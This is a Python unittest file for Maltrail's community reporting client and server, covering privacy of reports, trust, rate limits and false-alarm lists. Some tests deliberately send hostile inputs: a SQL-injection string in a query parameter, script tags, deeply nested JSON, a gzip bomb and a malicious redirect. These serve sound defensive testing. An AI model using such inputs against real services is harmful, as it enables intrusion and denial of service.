#!/usr/bin/env python3
"""What leaves the network (core/community.py) and what the other end makes of it (community/server.py)."""

import base64
import glob
import gzip
import importlib.util
import io
import json
import os
import re
import sqlite3
import shutil
import socket
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from core import alert
from core import community
from core import detection
from core import log
from core import notify
from core import triage
from core import verdict
from core.settings import config

_spec = importlib.util.spec_from_file_location("community_server", os.path.join(ROOT, "community", "server.py"))
server = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(server)

DATE = community.yesterday()


def _line(src, sport, dst, dport, proto, kind, trail, info, reference):
    return '"%s 10:11:12.123456" secret-sensor %s %s %s %s %s %s %s "%s" "%s"\n' % (DATE, src, sport, dst, dport, proto, kind, trail, info, reference)


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="maltrail-test-")
        self.addCleanup(shutil.rmtree, self.dir, True)
        names = ("LOG_DIR", "TRAILS_FILE", "ENABLE_COMMUNITY", "COMMUNITY_URL", "UPDATE_SERVER", "STATIC_TRAILS_URL", "ALERT_CHANNELS", "ENABLE_COMMUNITY_FINDS")
        before = dict((_, config.get(_)) for _ in names)
        self.addCleanup(lambda: config.update(before))
        config.LOG_DIR, config.TRAILS_FILE = self.dir, os.path.join(self.dir, "trails.csv")
        config.ENABLE_COMMUNITY, config.UPDATE_SERVER, config.STATIC_TRAILS_URL = True, None, community._static_default()
        community._failed.update(at=0, why=None)
        community._asked["at"] = 0
        community._cache.update(sig=None, state={})
        with open(config.TRAILS_FILE, "w") as f:
            f.write('evil.example,"some malware","(static)"\n9.8.7.6,known attacker,"blocklist.de (+dshield.org)"\nown.example,mine,(custom)\n'
                    'maltrail-test.example.org,x,(static)\nremote.example,mine,(remote custom)\nfeed.example,mine,my-feed.example\n')
        with open(os.path.join(self.dir, "%s.log" % DATE), "w") as f:
            f.write(_line("192.168.77.1", "4001", "10.0.0.53", "53", "UDP", "DNS", "evil.example", "some malware", "(static)"))
            f.write(_line("192.168.77.2", "4002,4003", "10.0.0.53", "53", "UDP", "DNS", "(host-of-user).evil.example", "some malware", "(static)"))
            f.write(_line("9.8.7.6", "4004", "192.168.77.3", "22", "TCP", "IP", "9.8.7.6", "known attacker", "blocklist.de (+dshield.org)"))
            for trail, reference in (("own.example", "(custom)"), ("own.example", "(static)"), ("remote.example", "(remote custom)"), ("feed.example", "my-feed.example"),
                                     ("intranet.corp", "(static)"), ("intranet.corp", "(heuristic)"), (detection.NAME, "(static)")):
                f.write(_line("192.168.77.9", "4005", "10.0.0.53", "53", "UDP", "DNS", trail, "mine", reference))


class ReportTest(Base):
    def test_only_public_trails(self):
        report = community.report(DATE)
        found = dict((_["trail"], _) for _ in report["trails"])
        self.assertEqual(set(found), {"evil.example", "9.8.7.6"})
        self.assertEqual((found["evil.example"]["events"], found["evil.example"]["devices"], found["evil.example"]["inbound"]), (3, 2, False))
        self.assertEqual((found["9.8.7.6"]["events"], found["9.8.7.6"]["devices"], found["9.8.7.6"]["inbound"]), (1, 1, True))
        self.assertEqual(set(report), {"version", "date", "finds", "setup", "trails"})
        self.assertEqual(set(found["9.8.7.6"]), {"trail", "type", "list", "events", "devices", "inbound", "connected", "false_alarm"})
        self.assertEqual((found["9.8.7.6"]["list"], found["evil.example"]["list"]), ("blocklist.de", "static"))

    def test_nothing_of_the_network(self):
        text = json.dumps(community.report(DATE))
        self.assertIn("evil.example", text)
        for secret in ("192.168.", "10.0.0.", "secret-sensor", "intranet", "own.example", "mine", "10:11"):
            self.assertNotIn(secret, text)

    def test_setup(self):
        now = time.time()
        rows = [{"sensor": "secret-one", "address": "local", "uptime": 1000, "captured": 5000000, "dropped": 5000, "devices": 12, "last_seen": now}, {"sensor": "secret-two", "address": "10.0.0.9", "uptime": 1000, "captured": 9, "dropped": 9, "devices": 300, "last_seen": now},
                {"sensor": "secret-dead", "address": "10.0.0.8", "uptime": 1000, "captured": 9, "dropped": 9, "last_seen": now - 90000}]
        config.ALERT_CHANNELS = [json.dumps({"id": "one", "kind": "telegram", "name": "secret", "settings": {"token": "secret"}})]  # nosec B105
        with mock.patch.object(log, "sensor_status", lambda: rows):
            setup = community.setup()
        self.assertEqual([setup[_] for _ in ("sensors", "remote_sensors", "packets", "lost", "alerts", "cores", "devices")], [2, 1, 5000, 0.1, ["telegram"], community.CPU_CORES, [300, 12]])
        self.assertNotIn("secret", json.dumps(setup))
        self.assertNotIn("10.0.0.", json.dumps(setup))
        self.assertNotIn(socket.gethostname().lower(), json.dumps(setup))
        self.assertEqual(server.checked_setup(setup), dict((name, value) for name, value in setup.items() if value is not None))     # the other end takes all of it
        self.assertEqual(set(server.ALERTS), set(_["key"] for _ in notify.KINDS))
        with mock.patch.object(community, "_read", lambda path: {"/proc/device-tree/model": "Raspberry Pi 3 Model B Rev 1.2\0", "/etc/os-release": 'NAME="Debian GNU/Linux"\nVERSION_ID="13"\nID=debian\n'}.get(path, "")):
            setup = community.setup()
        self.assertEqual((setup["machine"], setup["os"], setup["packets"], setup["lost"]), ("Raspberry Pi 3", "debian 13", None, None))
        self.assertEqual((server._hardware(setup), server._system(dict(setup, container=False)), server._system(dict(setup, container=True))), ("Raspberry Pi 3", "Debian 13", "Container"))

    def test_a_list_from_elsewhere(self):
        # its owner's trails carry the label of ours
        config.STATIC_TRAILS_URL = "https://trails.corp.example/trails.csv"
        self.assertEqual([_["trail"] for _ in community.report(DATE)["trails"]], ["9.8.7.6"])
        config.STATIC_TRAILS_URL, config.UPDATE_SERVER = community._static_default(), "http://10.0.0.1:8338/trails"
        self.assertEqual([_["trail"] for _ in community.report(DATE)["trails"]], ["9.8.7.6"])

    def test_marked_as_false_positive(self):
        with open(os.path.join(self.dir, "%s.log" % DATE)) as f:
            uid = alert.threat_uid(alert.parse_event_line(f.readline()))
        self.assertFalse(any(_["false_alarm"] for _ in community.report(DATE)["trails"]))
        triage.sync("somebody", {"triage": {uid: "fp"}})
        self.assertEqual([_["trail"] for _ in community.report(DATE)["trails"] if _["false_alarm"]], ["evil.example"])

    def test_a_large_day(self):
        with open(config.TRAILS_FILE, "a") as f, open(os.path.join(self.dir, "%s.log" % DATE), "a") as g:
            for number in range(6000):
                trail = "%s%d.example" % ("a" * 60, number)
                f.write('%s,x,(static)\n' % trail)
                g.write(_line("192.168.77.1", "4001", "10.0.0.53", "53", "UDP", "DNS", trail, "x", "(static)"))
            for number in range(20):        # longer than the server takes
                f.write('%s%d.example,x,(static)\n' % ("b." * 300, number))
                g.write(_line("192.168.77.1", "4001", "10.0.0.53", "53", "UDP", "DNS", "%s%d.example" % ("b." * 300, number), "x", "(static)"))
        found = community.report(DATE)["trails"]
        self.assertGreater(len(found), 4900)
        self.assertLessEqual(len(found), server.MAX_TRAILS)
        self.assertLess(len(json.dumps(found)), server.MAX_UNPACKED)
        server.checked(json.dumps(dict(community.report(DATE), id="0" * 32)).encode("utf8"))

    def test_a_day_without_a_log(self):
        self.assertEqual(community.report("2020-01-01")["trails"], [])

    def test_every_feed_is_known(self):
        names = set()
        for path in glob.glob(os.path.join(ROOT, "feeds", "*.py")):
            with open(path, encoding="utf8") as f:
                names.update(re.findall(r'(?m)^__reference__ = "([^"]+)"', f.read()))
        self.assertEqual(names | {"static"}, community.PUBLIC)


class ServerTest(Base):
    def setUp(self):
        Base.setUp(self)
        self.password = b"right"
        self.store, servers = server.serve(self.dir, ("127.0.0.1", 0), ("127.0.0.1", 0), self.password)
        for _ in servers:
            self.addCleanup(_.server_close)
            self.addCleanup(_.shutdown)
        self.store.published.load(["evil.example,x,y", "9.8.7.6,x,y", "other.example,x,y"])
        server.Review.wrong.clear()
        self.public, self.review = ["http://127.0.0.1:%d" % _.server_address[1] for _ in servers]
        config.COMMUNITY_URL = self.public + "/"

    def ask(self, url, content=None, **headers):
        request = urllib.request.Request(url, content, dict((name.replace("_", "-"), value) for name, value in headers.items()))
        try:
            with urllib.request.urlopen(request, timeout=20) as reply:  # nosec B310
                return reply.getcode(), reply.read().decode("utf8")
        except urllib.error.HTTPError as ex:
            return ex.code, ex.read().decode("utf8")

    def post(self, content, pack=True, address=None, path="/v1/report"):
        content = content if isinstance(content, bytes) else json.dumps(content).encode("utf8")
        code, text = self.ask(self.public + path, gzip.compress(content) if pack else content, **({"X_Forwarded_For": "1.1.1.1, %s" % address} if address else {}))
        return code, json.loads(text)

    def page(self, path, content=None, password=b"right", **headers):
        headers = dict({"Authorization": "Basic " + base64.b64encode(b"me:" + password).decode("ascii")} if password else {}, **headers)
        if content is not None:
            headers.setdefault("Content_Type", "application/json")
            content = json.dumps(content).encode("utf8")
        code, text = self.ask(self.review + path, content, **headers)
        return code, json.loads(text) if text[:1] == "{" else text

    def counted(self):
        """What counts already, from networks with enough days"""

        with self.store.lock:
            return [dict(zip(("trail", "inside", "marked", "sort"), _)) for _ in self.store.db.execute("SELECT t.trail, s.inside, s.marked, s.sort FROM summary s JOIN trails t ON t.id = s.trail WHERE s.inside > 0 AND t.trail NOT IN (SELECT trail FROM decisions) ORDER BY t.trail")]

    def rows(self, view, more=""):
        code, answer = self.page("/api/rows?view=%s%s" % (view, more))
        self.assertEqual(code, 200)
        return answer["rows"]

    def entry(self, trail="evil.example", **more):
        return dict({"trail": trail, "type": "DNS", "list": "static", "events": 5, "devices": 1, "inbound": False, "connected": True, "false_alarm": False}, **more)

    def network(self, number, *trails, **more):
        return dict({"id": "%032x" % number, "version": "4.0", "date": DATE, "trails": list(trails) or [self.entry()]}, **more)

    def trusted(self, number, *trails):
        """A network that reports from a place of its own for the fourth day."""

        self.assertEqual(self.post(self.network(number, *trails), address="5.5.%d.1" % number)[0], 200)
        self.grow_old()

    def grow_old(self):
        with self.store.lock, self.store.db:
            self.store.db.execute("UPDATE networks SET days = 3")
        self.store.refresh()

    def test_the_whole_way(self):
        self.assertTrue(community.step())
        self.assertEqual((community.status()["date"], community.seen("evil.example")), (DATE, None))
        self.assertFalse(community.step())                              # once a day
        self.trusted(1)
        self.trusted(2)
        community.send(DATE)
        self.assertEqual(community.seen("evil.example"), {"others": 0, "networks": 3})        # two others: a number could tell who
        self.assertIsNone(community.seen("9.8.7.6"))
        self.trusted(3)
        self.trusted(3)                                                 # sent twice, counted once
        community.send(DATE)
        self.assertEqual(community.seen("evil.example"), {"others": 3, "networks": 4})
        self.assertIsNone(community.seen("9.8.7.6"))
        self.assertNotIn("evil.example", self.ask(self.public + "/")[1])

        ident = community.state()["id"]
        config.ENABLE_COMMUNITY = False
        self.assertIsNone(community.seen("evil.example"))
        self.assertFalse(community.step())
        self.assertFalse(os.path.exists(community._path()))
        self.assertEqual(self.store.db.execute("SELECT COUNT(*), COUNT(DISTINCT network) FROM networks LEFT JOIN hits ON network = id").fetchone(), (3, 3))     # deleted there too
        config.ENABLE_COMMUNITY = True
        self.assertTrue(community.step())
        self.assertNotEqual(community.state()["id"], ident)

    def test_leaving_is_tried_again(self):
        good, now = config.COMMUNITY_URL, time.time()
        self.assertTrue(community.step(now))
        config.ENABLE_COMMUNITY, config.COMMUNITY_URL = False, "http://127.0.0.1:9"
        community.step(now)
        self.assertTrue(os.path.exists(community._path()))
        config.COMMUNITY_URL = good
        community.step(now + 60)
        self.assertTrue(os.path.exists(community._path()))
        community.step(now + 3700)
        self.assertFalse(os.path.exists(community._path()))
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM networks").fetchone(), (0,))
        config.ENABLE_COMMUNITY = True
        community.step(now)
        config.ENABLE_COMMUNITY, config.COMMUNITY_URL = False, "http://127.0.0.1:9"
        os.utime(community._path(), (now - 8 * 86400, now - 8 * 86400))
        community._failed["at"] = 0
        community.step(now)                                             # nobody there for a week
        self.assertFalse(os.path.exists(community._path()))

    def test_nothing_without_a_yes(self):
        self.store.published.hashes = None
        for answer in (None, False):
            config.ENABLE_COMMUNITY = answer
            self.assertFalse(community.step())
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM networks").fetchone(), (0,))
        config.ENABLE_COMMUNITY = True
        self.assertFalse(community.step())                              # the server has no list yet: later
        self.assertIn("503", community.status()["problem"])

    def test_the_other_end_is_away(self):
        good, now = config.COMMUNITY_URL, time.time()
        config.COMMUNITY_URL = "http://127.0.0.1:9"
        self.assertFalse(community.step(now))
        self.assertTrue(community.status()["problem"])
        ident = community.state()["id"]
        config.COMMUNITY_URL = good
        self.assertFalse(community.step(now + 600))         # not every minute
        self.assertTrue(community.step(now + 3700))
        self.assertIsNone(community.status()["problem"])
        self.assertEqual(community.state()["id"], ident)
        config.COMMUNITY_URL = self.review                  # something else answers there
        self.assertRaises(ValueError, community.send, DATE)

    def test_later_days_are_spread(self):
        community.send(DATE)
        state = community.state()
        midnight = time.mktime(time.strptime(time.strftime("%Y-%m-%d"), "%Y-%m-%d"))
        for ident, hour, expected in (("00000000", 0, True), ("%08x" % (5 * 3600), 1, False), ("%08x" % (5 * 3600), 5.5, True)):
            community._save(dict(state, id=ident + "0" * 24, date="2020-01-01"))
            self.assertEqual(community.step(midnight + hour * 3600), expected)

    def test_false_alarm(self):
        event = alert.parse_event_line(_line("192.168.77.1", "4001", "10.0.0.53", "53", "UDP", "DNS", "(www).evil.example", "some malware", "(static)"))
        fields = [None] * 8 + ["(www).evil.example", "some malware", "(static)"]
        self.assertFalse(community.is_false_event(fields))
        self.assertEqual(self.page("/api/decide", {"trail": "evil.example", "kind": "false", "reason": "used by <b>many</b>"})[0], 200)
        self.assertTrue(community.fetch_false_alarms())
        self.assertFalse(community.fetch_false_alarms())        # 304
        self.assertEqual(community.false_alarms(), {"evil.example": "used by <b>many</b>"})
        self.assertTrue(community.is_false_event(fields))
        self.assertTrue(community.is_false_alarm(verdict.Day().add(event).norm, event["reference"]))
        self.assertFalse(community.is_false_event(fields[:10] + ["(custom)"]))              # one's own trail
        self.assertFalse(community.is_false_event(fields[:10] + ["(heuristic)"]))
        self.assertFalse(community.is_false_event([None] * 8 + ["other.example", "x", "(static)"]))
        community.send(DATE)                                                                # a report does not lose the list
        self.assertTrue(community.false_alarms())
        config.ENABLE_COMMUNITY = False
        self.assertFalse(community.is_false_event(fields))
        config.ENABLE_COMMUNITY = True
        self.assertEqual([_["trail"] for _ in self.rows("false")], ["evil.example"])
        self.page("/api/decide", {"trail": "evil.example", "kind": None})
        self.assertTrue(community.fetch_false_alarms())
        self.assertEqual(community.false_alarms(), {})
        self.assertEqual(len(self.rows("journal")), 2)

    def test_checked_by_maltrail(self):
        """What a person looked at and kept reaches the members too, also those who come from a version that did not know that"""

        why = lambda reference="(static)": community.confirmed("evil.example", reference)
        community.fetch_false_alarms()
        self.assertIsNone(why())
        self.store.decide("evil.example", "real", "a <b>miner</b>")
        self.assertTrue(community.fetch_false_alarms())
        self.assertFalse(community.fetch_false_alarms())        # 304
        self.assertEqual((why(), why("(custom)"), why("x (heuristic)"), community.confirmed("other.example", "(static)")), ("a <b>miner</b>", None, None, None))
        self.assertFalse(community.is_false_alarm("evil.example", "(static)"))
        before = community.state()                               # as 4.0-rc6 left it: it had the same answer and the same tag, and kept one half
        del before["confirmed"]
        community._save(before)
        self.assertTrue(community.fetch_false_alarms())
        self.assertEqual(why(), "a <b>miner</b>")
        community.send(DATE)
        self.assertEqual(why(), "a <b>miner</b>")
        self.store.false_alarms = (b'{"false_alarms": {}}', '"older"')     # a community server of one's own that was not updated
        self.assertTrue(community.fetch_false_alarms())
        self.assertIsNone(why())
        self.store.decide("evil.example", "false", "wrong after all")
        self.assertTrue(community.fetch_false_alarms())
        self.assertIsNone(why())
        self.assertTrue(community.is_false_alarm("evil.example", "(static)"))

    def test_whose_reports_helped(self):
        find = {"how": "server", "what": "bad.example", "events": 2, "sources": 1}
        ask = lambda number, *trails, **more: self.post(self.network(number, *trails, **more), address="5.5.%d.1" % number)[1]["helped"]
        self.assertEqual(ask(1, finds=[find]), {"false": 0, "real": 0, "add": 0})
        ask(2)
        self.store.decide("evil.example", "false", "harmless")
        self.store.decide("bad.example", "add")
        self.assertEqual((ask(1, finds=[find]), ask(2), ask(3)), ({"false": 1, "real": 0, "add": 1}, {"false": 1, "real": 0, "add": 0}, {"false": 0, "real": 0, "add": 0}))      # the third came too late
        with self.store.lock, self.store.db:
            self.store.db.execute("DELETE FROM decisions")       # corrected in the list since
        self.assertEqual(ask(1)["false"], 1)
        self.store.decide("evil.example", "real")                # another opinion
        self.assertEqual(ask(2), {"false": 0, "real": 1, "add": 0})
        self.store.decide("evil.example", None)
        self.assertEqual(ask(2), {"false": 0, "real": 0, "add": 0})
        self.store.decide("evil.example", "false", "harmless")
        with self.store.lock, self.store.db:
            self.store.db.execute("DROP TABLE credits")          # a database from before there were any
        self.store = server.Store(self.store.path.rpartition(os.sep)[0])
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM credits WHERE kind = 'false'").fetchone()[0], 3)
        community.send(DATE)
        community._save(dict(community.state(), helped={"false": 1, "add": 2}))
        self.assertEqual(community.status()["helped"], {"false": 1, "add": 2})
        self.assertIn("helped to correct 1 false alarm and to add 2 new trails.", self._cli("community"))

    def test_a_bad_list_of_false_alarms(self):
        community._save({"id": "1" * 32, "false_alarms": {"evil.example": "x"}, "tag": "old"})
        for bad in ("[]", "null", '{"false_alarms": []}', "<html>", '{"other": {}}'):
            self.store.false_alarms = (bad.encode("utf8"), '"new"')
            self.assertFalse(community.fetch_false_alarms(), bad)
            self.assertEqual(community.false_alarms(), {"evil.example": "x"}, bad)          # the last good one stays
        newer = {"format": 9, "false_alarms": dict({"good.example": "why", "long.example": "x" * 300, "other.example": {"why": "an object"}, "": "x", "y" * 600: "x"}, **dict(("z%d" % _, "") for _ in range(6000)))}
        self.store.false_alarms = (json.dumps(newer).encode("utf8"), '"newer"')             # what is not understood is left out, not everything with it
        self.assertTrue(community.fetch_false_alarms())
        found = community.false_alarms()
        self.assertEqual((found["good.example"], found["long.example"], found["other.example"], len(found)), ("why", "x" * 200, "", community.MAX_FALSE_ALARMS))

    def test_taken_off_the_list(self):
        """A CDN's name was an APT in 51 devices' alerts. The list was right an hour later, the alerts a day later"""

        self.trusted(1)
        self.trusted(2, self.entry("other.example"))
        self.assertFalse(community.fetch_false_alarms() and community.false_alarms(), "the control: all of it is on the list")
        self.store.published.load(["9.8.7.6,x,y", "other.example,x,y"])
        self.store.compare()
        self.assertTrue(community.fetch_false_alarms())
        self.assertEqual(community.false_alarms(), {"evil.example": community.RETIRED})
        self.assertTrue(community.is_false_alarm("evil.example", "(static)"))
        self.assertFalse(community.is_false_alarm("evil.example", "abuse.ch"), "a feed still has it")
        self.store.decide("evil.example", "false", "a CDN")
        self.assertTrue(community.fetch_false_alarms())
        self.assertEqual(community.false_alarms(), {"evil.example": "a CDN"}, "what a person wrote says more")
        self.store.decide("evil.example", None)
        self.store.published.load(["evil.example,x,y", "9.8.7.6,x,y", "other.example,x,y"])
        self.store.compare()
        self.assertTrue(community.fetch_false_alarms())
        self.assertEqual(community.false_alarms(), {}, "it is back on the list")
        with open(os.path.join(ROOT, "html", "js", "main.js"), encoding="utf8") as f:
            self.assertIn('RETIRED = "%s"' % community.RETIRED, f.read())
        self.assertEqual(server.RETIRED, community.RETIRED)

    def test_fixed_in_the_list(self):
        for trail in ("evil.example", "gone.example", "long-gone.example"):
            self.store.decide(trail, "false", "a mistake")
        with self.store.lock, self.store.db:
            self.store.db.execute("UPDATE decisions SET gone = '2020-01-01' WHERE trail LIKE 'long%'")
        self.store.trim()
        self.assertEqual(dict((_["trail"], bool(_["gone"])) for _ in self.rows("false")), {"evil.example": False, "gone.example": True})
        self.assertNotIn(b"long-gone", self.store.false_alarms[0])

    def test_trust(self):
        self.post(self.network(1), address="5.5.1.1")
        self.store.refresh()
        self.assertEqual((self.counted(), len(self.rows("every"))), ([], 1))
        for back in range(0, 4):                            # four days in one minute are one day
            self.assertEqual(self.post(self.network(1, date=server._day(back)), address="5.5.1.1")[0], 200)
        self.assertEqual(self.store.db.execute("SELECT days FROM networks").fetchone(), (1,))
        for days in (2, 3):
            with self.store.lock, self.store.db:
                self.store.db.execute("UPDATE networks SET last = '2020-01-01'")
            self.post(self.network(1), address="5.5.1.1")
            self.assertEqual(self.store.db.execute("SELECT days FROM networks").fetchone(), (days,))
        self.store.refresh()
        self.assertEqual([(_["trail"], _["inside"]) for _ in self.counted()], [("evil.example", 1)])

    def test_who_contributes(self):
        of = self.store.countries.of
        self.assertEqual([of(_) for _ in ("161.53.72.120", "::ffff:161.53.72.120", "2001:b68::1", "192.168.0.7", "::1", "x")], ["HR", "HR", "HR", "", "", ""])
        self.assertEqual(self.post(self.network(1), address="161.53.72.120")[0], 200)
        self.assertEqual(self.post(self.network(1), address="10.0.0.1")[0], 200)        # not known now, so what was known stays
        self.assertEqual(self.post(self.network(2), address="8.8.8.8")[0], 200)
        found = self.page("/api/overview")[1]["contributors"]
        self.assertEqual((found["count"], sorted(map(tuple, found["countries"]))), (2, [("HR", 1), ("US", 1)]))
        self.assertEqual([_["country"] for _ in self.rows("networks", "&q=croatia&countries=HR")], ["HR"])
        self.assertEqual(self.rows("networks", "&q=croatia&countries=')%20OR%201%20--"), [])
        self.assertEqual([_["country"] for _ in self.rows("networks", "&sort=-country")], ["US", "HR"])

    def test_one_place_is_one_network(self):
        for number in range(1, 9):
            self.post(self.network(number), address="5.5.5.%d" % number)
        self.trusted(9)
        self.assertEqual([_["inside"] for _ in self.counted()], [2])
        self.assertEqual((server.place_of("5.5.5.9"), server.place_of("::ffff:5.5.5.9"), server.place_of("2001:db8:1:2::3"), server.place_of("x")), ("5.5.5.0/24", "5.5.5.0/24", "2001:db8:1::/48", "?"))

    def test_too_many_new_networks(self):
        codes = [self.post(self.network(_), address="5.5.5.%d" % _)[0] for _ in range(server.MAX_NEW + 5)]
        self.assertEqual(codes, [200] * server.MAX_NEW + [429] * 5)
        self.assertEqual(self.post(self.network(0), address="5.5.5.5")[0], 200)     # a known one still may
        self.assertEqual(self.post(self.network(999), address="5.5.6.6")[0], 200)
        self.assertEqual(self.store.counted["new"], server.MAX_NEW + 1)             # the refused ones took nobody's place
        codes = [self.post(self.network(0), address="5.5.5.5")[0] for _ in range(server.MAX_REPORTS)]
        self.assertEqual((codes[0], codes[-1]), (200, 429))
        for name in os.listdir(self.dir):
            if name.startswith("community.sqlite"):
                with open(os.path.join(self.dir, name), "rb") as f:
                    self.assertNotIn(b"5.5.5.", f.read())

    def test_names_that_are_not_ours(self):
        self.trusted(1, self.entry(), self.entry("google.example"), self.entry("192.168.1.1", type="IP", list="blocklist.de"), self.entry("9.9.9.7", type="IP", list="blocklist.de"), self.entry("a b", list="openphish.com"))
        self.assertEqual({_["trail"] for _ in self.rows("every")}, {"evil.example", "9.9.9.7"})
        self.assertEqual([(_["unknown"], _["trails"]) for _ in self.rows("networks")], [(3, 5)])

    def limits(self, **values):
        for name, value in values.items():
            self.addCleanup(setattr, server, name, getattr(server, name))
            setattr(server, name, value)

    def flood(self, number, count, place=None):
        return self.post(self.network(number, *[self.entry("n%d-%d.example" % (number, _), list="openphish.com") for _ in range(count)]), address="5.5.%d.1" % (place or number))[0]

    def count(self, table):
        return self.store.db.execute("SELECT COUNT(*) FROM %s" % table).fetchone()[0]  # nosec B608

    def test_survey(self):
        pi = {"os": "debian 13", "arch": "aarch64", "python": "3.13", "container": False, "machine": "Raspberry Pi 4", "cores": 4, "memory": 4, "sensors": 1, "remote_sensors": 0, "packets": 1000, "lost": 0.01, "alerts": ["email", "slack"]}
        def send(number, setup, place=None):
            self.assertEqual(self.post(self.network(number, setup=setup), address="5.5.%d.1" % (place or number))[0], 200)
        for number in range(1, 5):
            send(number, dict(pi, packets=number * 1000, lost=5 if number == 4 else 0))
        self.grow_old()
        self.assertIn("starts when 5 networks", self.ask(self.public + "/")[1])
        for number, bad in enumerate((None, [], "x", {"os": "<script>", "machine": "Raspberry Pi buy-pills", "cores": "x", "memory": -1, "sensors": True, "packets": 1e400, "lost": 101, "alerts": ["<b>"], "python": "3.<b>"},
                                      {"os": "debian buy-pills", "machine": "buy pills", "python": "buy pills", "arch": "buy pills", "x": "y"}, {"os": 5, "alerts": [[]], "container": "x"}), 10):
            send(number, bad)
        for number in range(20, 36):        # one place, one vote
            send(number, dict(pi, os="alpine 3.20"), place=1)
        self.grow_old()
        text = self.ask(self.public + "/")[1]
        self.assertIn("10 networks, the last 30 days", text)
        self.assertRegex(text, r"<tr><td>Raspberry Pi 4<td>4<td>\d,000<td>3,000<td>75%</tr>")
        self.assertIn("<span>Debian 13</span>", text)
        self.assertNotIn("Alpine", text)
        for word in ("script>", "pills", "<b><", "5.5."):
            self.assertNotIn(word, text)
        self.assertIn("Raspberry Pi 4", [_["hardware"] for _ in self.rows("networks")])

    def test_floods_of_names(self):
        self.limits(MAX_UNLISTED=40, MAX_UNLISTED_PLACE=30, MAX_UNLISTED_PLACE_NEWCOMER=12)
        self.assertEqual((self.flood(1, 20), self.count("trails")), (200, 12))
        self.assertEqual((self.flood(2, 20, place=1), self.count("trails")), (200, 12))         # another id, the same place
        self.assertEqual((self.flood(3, 20), self.count("trails")), (200, 20))                  # newcomers may use half of the day
        self.grow_old()
        self.assertEqual((self.flood(3, 30), self.count("trails")), (200, 40))
        self.assertEqual((self.flood(4, 1), self.post(self.network(4))[0]), (200, 200))

    def test_floods_of_rows(self):
        self.limits(MAX_ROWS=100, MAX_ROWS_PLACE=90, MAX_ROWS_PLACE_NEWCOMER=30)
        for _ in range(20):
            self.assertEqual(self.flood(1, 20), 200)            # sent again it takes no more room
        self.assertEqual((self.store.counted["rows"], self.count("hits")), (20, 20))
        self.assertEqual(self.flood(2, 20, place=1), 429)
        self.assertEqual((self.flood(3, 25), self.flood(4, 10)), (200, 429))                    # newcomers may use half of the day
        self.grow_old()
        self.assertEqual((self.flood(1, 60), self.count("hits")), (200, 85))
        self.limits(MAX_NETWORKS=2)
        self.assertEqual((self.post(self.network(7), address="5.5.7.1")[0], self.post(self.network(3), address="5.5.3.1")[0]), (503, 200))

    def test_nested_reports_are_not_read(self):
        started = time.time()
        for path in ("/v1/report", "/v1/leave"):
            self.assertEqual(self.post(b'{"trails": [' + b"[" * 400 * 1024 + b"]" * 400 * 1024 + b"]}", path=path)[0], 400)
            self.assertEqual(self.post(b"[" + b"[]," * 300000 + b"0]", path=path)[0], 400)
        self.assertLess(time.time() - started, 3)
        with mock.patch.object(server.json, "loads", side_effect=AssertionError):
            self.assertRaises(server.Refused, server.unpack, gzip.compress(b"[]," * 300000))

    def test_only_days_that_exist(self):
        with mock.patch.object(server, "_day", lambda back=0: "2026-%s" % {-1: "01-01", 0: "12-31"}.get(back, "12-%02d" % (31 - back))):
            for date, good in (("2026-12-31", True), ("2026-12-28", True), ("2026-12-32", False), ("2026-12-99", False), (5, False), ([], False)):
                content = json.dumps(self.network(1, date=date)).encode("utf8")
                if good:
                    self.assertEqual(server.checked(content)[2], date)
                else:
                    self.assertRaises(server.Refused, server.checked, content)

    def test_a_server_gone_bad(self):
        """What can the other end do to this one?"""

        asked, answers = [], {}

        class Bad(server.BaseHTTPRequestHandler):
            def do_GET(self):
                asked.append((self.path, self.headers.get("User-Agent")))
                size = int(self.headers.get("Content-Length") or 0)
                self.rfile.read(size)
                code, headers, content = answers.get(self.path, (404, {}, b""))
                self.send_response(code)
                for name, value in dict(headers, **{"Content-Length": str(len(content))}).items():
                    self.send_header(name, value)
                self.end_headers()
                self.wfile.write(content)
            do_POST = do_GET

            def log_message(self, *_):
                pass

        bad = server.HTTPServer(("127.0.0.1", 0), Bad)
        threading.Thread(target=bad.serve_forever, kwargs={"poll_interval": 0.1}, daemon=True).start()
        self.addCleanup(bad.server_close)
        self.addCleanup(bad.shutdown)
        config.COMMUNITY_URL = "http://127.0.0.1:%d" % bad.server_address[1]
        packed = {"Content-Encoding": "gzip"}
        for code, headers, content in ((302, {"Location": "/reboot"}, b""), (200, {}, b'"Infinity"'), (200, {}, b"[" * 5000), (200, {}, b'{"networks": 1, "seen": [' + b"[]," * 200000 + b"0]}"),
                                       (200, packed, gzip.compress(b" " * 20 * 1024 * 1024))):
            answers["/v1/report"] = answers["/v1/false-alarms"] = (code, headers, content)
            community._failed.update(at=0, why=None)
            community._asked["at"] = 0
            before, now = len(asked), time.time()
            self.assertFalse(community.step(now))
            self.assertFalse(community.step(now + 60))
            self.assertEqual(len(asked) - before, 2, content[:50])          # one of each, not every minute
            self.assertTrue(community.status()["problem"])
        self.assertNotIn("/reboot", [_[0] for _ in asked])
        self.assertEqual({_[1] for _ in asked}, {"Maltrail/%s" % community.VERSION})       # nothing about the machine
        answers["/v1/report"] = (200, {}, b'{"networks": 9, "seen": {"evil.example": 5, "never-sent.example": 5}}')
        community.send(DATE)
        self.assertEqual(community.state()["seen"], {"evil.example": 5})

    def test_no_room(self):
        self.addCleanup(setattr, server, "MAX_SIZE", server.MAX_SIZE)
        self.trusted(1)
        self.post(self.network(2, self.entry("other.example")), address="5.5.2.1")
        with self.store.lock, self.store.db:
            self.store.db.executemany("INSERT INTO hits VALUES (?, 1, ?, 1, 1, 0, 0, 0)", [(server._day(day), trail) for day in range(2, 60) for trail in range(1, 500)])
        server.MAX_SIZE = self.store.size() // 2
        self.store.trim()
        self.assertLess(self.store.size(), server.MAX_SIZE * 0.9)
        self.assertFalse(self.store.full)
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM hits WHERE network = 2").fetchone(), (0,))     # who does not count goes first
        self.assertEqual(self.store.db.execute("SELECT MAX(day) FROM hits").fetchone(), (DATE,))                    # and the oldest days
